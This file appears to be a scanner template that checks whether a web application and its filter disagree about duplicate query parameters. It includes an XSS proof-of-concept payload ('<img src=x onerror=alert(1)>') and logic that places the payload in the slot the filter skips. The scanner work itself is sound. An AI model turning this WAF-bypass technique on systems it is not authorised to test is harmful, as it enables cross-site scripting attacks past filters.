'use strict';

/**
 * HTTP parameter pollution (first-vs-last parser differential).
 *
 * A filter and the application can disagree about which duplicate parameter is
 * authoritative. If the filter inspects the first `q` and the backend renders
 * the last, a payload placed in the last slot never passes in front of the
 * filter.
 *
 * The template first maps which slot the application uses with two harmless
 * markers, then puts the payload in that slot. The finding requires all three:
 * the singleton payload is blocked/escaped, the parser position is known, and
 * the duplicate request renders the payload live.
 */
const util = require('../util');

const MARK_A = 'nexus-hpp-first';
const MARK_B = 'nexus-hpp-second';
const PAYLOAD = '<img src=x onerror=alert(1)>';
const SAFE = 'nexus-hpp-safe';

function one(path, param, value) {
  return `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(value)}`;
}
function two(path, param, first, second) {
  return `${one(path, param, first)}&${encodeURIComponent(param)}=${encodeURIComponent(second)}`;
}

module.exports = {
  id: 'hpp-parser-differential',
  name: 'Parameter pollution parser differential',
  category: 'Injection',
  severity: 'High',
  description:
    'Maps whether the application uses the first or last duplicate query parameter, then sends the payload only in that slot with a safe value in the other. A live payload when the singleton payload was blocked means the filter inspected the other slot: two parsers disagree about the same request. The mapping step keeps this from firing on applications that simply concatenate or reflect both values.',
  tags: ['xss', 'waf-bypass', 'hpp', 'parameter-pollution', 'parser-differential'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/hpp', placeholder: '/search' },
    { name: 'param', label: 'Parameter', default: 'q', placeholder: 'q' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/hpp');
    const param = String(ctx.params.param || 'q');

    /* Control: the singleton payload must not already be live. */
    const single = await ctx.http(one(path, param, PAYLOAD));
    if (!single.ok) {
      ctx.log(`singleton request failed: ${single.error}`);
      return;
    }
    const singleBody = String(single.body || '');
    const singleAt = singleBody.indexOf(PAYLOAD);
    if (singleAt >= 0 && !util.inertContext(singleBody, singleAt, PAYLOAD)) {
      ctx.log('the singleton payload is already live; this is reflected XSS, not a parser differential');
      return;
    }

    /* Map the parser: which harmless marker does the application use? */
    const map = await ctx.http(two(path, param, MARK_A, MARK_B));
    if (!map.ok) {
      ctx.log(`mapping request failed: ${map.error}`);
      return;
    }
    const mapBody = String(map.body || '');
    const usesLast = mapBody.includes(MARK_B);
    const usesFirst = mapBody.includes(MARK_A);
    if (usesLast === usesFirst) {
      ctx.log('both markers are present or neither is; the application does not select a single duplicate slot');
      return;
    }
    const position = usesLast ? 'last' : 'first';

    const attackUrl = usesLast
      ? two(path, param, SAFE, PAYLOAD)
      : two(path, param, PAYLOAD, SAFE);
    const res = await ctx.http(attackUrl);
    if (!res.ok) {
      ctx.log(`duplicate request failed: ${res.error}`);
      return;
    }
    const body = String(res.body || '');
    const at = body.indexOf(PAYLOAD);
    if (at < 0) {
      ctx.log('the payload is not reflected in the selected slot');
      return;
    }
    const inert = util.inertContext(body, at, PAYLOAD);
    if (inert) {
      ctx.log(`the selected-slot payload is inert: ${inert}`);
      return;
    }

    ctx.finding({
      severity: 'High',
      title: `Parameter pollution bypass in "${param}" (filter reads one duplicate, app renders the ${position})`,
      endpoint: res.url,
      param,
      payload: PAYLOAD,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        parser: `the application uses the ${position} duplicate parameter`,
        singleton: single.status >= 400
          ? `singleton payload rejected with status ${single.status}`
          : 'singleton payload was escaped or removed',
        duplicate: 'payload placed only in the slot the application uses, safe marker in the other',
        parsed: 'payload is live in the parsed markup',
        sample: util.snippet(body, PAYLOAD, 160),
      },
    });
  },
};